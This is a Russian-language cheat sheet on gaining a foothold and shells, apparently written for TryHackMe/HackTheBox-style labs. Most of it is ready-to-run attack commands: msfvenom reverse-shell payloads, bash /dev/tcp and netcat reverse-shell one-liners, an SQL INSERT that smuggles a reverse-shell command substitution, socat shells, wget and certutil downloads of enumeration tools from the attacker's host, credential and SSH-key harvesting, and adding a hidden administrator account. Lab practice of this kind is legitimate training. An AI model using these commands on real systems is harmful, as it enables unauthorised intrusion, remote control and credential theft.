# 5. Foothold & Shells

## msfvenom

Синтаксис имени payload'а: `<OS>/<arch>/<payload>`, например
`linux/x86/shell_reverse_tcp`.

```bash
msfvenom --list payloads
```

Windows x64 reverse shell (.exe):
```bash
msfvenom -p windows/x64/shell/reverse_tcp -f exe -o shell.exe LHOST=<ip> LPORT=<port>
```

Linux x64 meterpreter (.elf):
```bash
msfvenom -p linux/x64/meterpreter/reverse_tcp -f elf -o shell LHOST=<ip> LPORT=443
```

Ключи:
- `-f <format>` — формат вывода (exe, elf, raw, php, ...)
- `-o <file>` — куда сохранить
- `LHOST=<ip>` — IP для обратного коннекта (на THM/HTB — адрес `tun0`)
- `LPORT=<port>` — 0–65535, порты < 1024 требуют root/слушатель с правами root

## Reverse shell one-liners
```bash
bash -c "bash -i >& /dev/tcp/<ip>/<port> 0>&1"
mkfifo /tmp/f; nc -lvnp <port> < /tmp/f | /bin/sh >/tmp/f 2>&1; rm /tmp/f
```
Через SQL injection в INSERT (RCE через подстановку команды в значение
колонки, которое потом исполняется бэкенд-скриптом):
```sql
INSERT INTO <table> (<col>, <col2>) VALUES ('x', '$(rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc <ip> <port> >/tmp/f)');
```

## Листенеры
```bash
nc -lnvp <port>
rlwrap nc -lvnp <port>                         # rlwrap = история/редактирование строки в шелле
socat TCP-L:<port> FILE:`tty`,raw,echo=0
socat TCP:<attacker-ip>:<attacker-port> EXEC:"bash -li",pty,stderr,sigint,setsid,sane
```

## Стабилизация TTY-шелла
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
export TERM=xterm
# затем:
# Ctrl+Z   (приостановить локальный nc/соединение)
stty raw -echo; fg
```
Подробности:
1. `pty.spawn` создаёт псевдотерминал — появляется нормальный bash вместо
   "сырого" шелла от `nc` (без автодополнения/истории/job control).
2. `TERM=xterm` — чтобы `clear`/`less`/`nano` и т.п. правильно понимали
   escape-последовательности.
3. `Ctrl+Z` — фонит ЛОКАЛЬНЫЙ `nc`-процесс (не удалённый bash!), возвращает
   в локальный терминал.
4. `stty raw -echo; fg` — настраивает локальный терминал в raw-режим и
   возвращает в foreground — теперь полноценный интерактивный шелл со
   стрелками, Ctrl+C и т.п.

## Доставка файлов на цель
```bash
# на атакующей машине:
python -m http.server

# на цели (Linux):
wget http://<attacker-ip>:8000/linpeas.sh
chmod +x linpeas.sh

# на цели (Windows):
certutil -urlcache -split -f http://<attacker-ip>:8000/winPEASx64.exe C:\Users\Public\winPEASx64.exe
```

## Передача файлов по SSH (если есть валидные креды/ключ)
```bash
scp <user>@<target>:/home/<user>/book.txt ./     # скачать файл с цели
scp ./linpeas.sh <user>@<target>:/tmp/           # закачать файл на цель
```
Удобно, когда на цели уже есть SSH-доступ — не нужно поднимать отдельный
HTTP-сервер, как для `wget`/`certutil`.

## Поиск учётки/доступа после первого шелла
- `/home/<user>/.ssh` — чужие SSH-ключи часто дают прямой доступ.
- Креды, оставленные в файлах/истории команд (см.
  [Privesc](../06-privesc/README.md)).
- Эксплойты вроде Dirty C0w, писаемые `/etc/shadow`/`/etc/passwd` →
  добавление своего пользователя.
- На Windows: пароли сервисов в реестре (VNC — часто plaintext), конфиги
  FTP-серверов (`FileZilla Server.xml` в `C:\Program Files\FileZilla
  Server\` или `C:\xampp\FileZilla Server\` — MD5 или plaintext в
  зависимости от версии).
- Добавление пользователя/админа вручную (если уже есть code exec с
  нужными правами):
  ```
  net user <username> <password> /add
  net localgroup administrators <username> /add
  ```
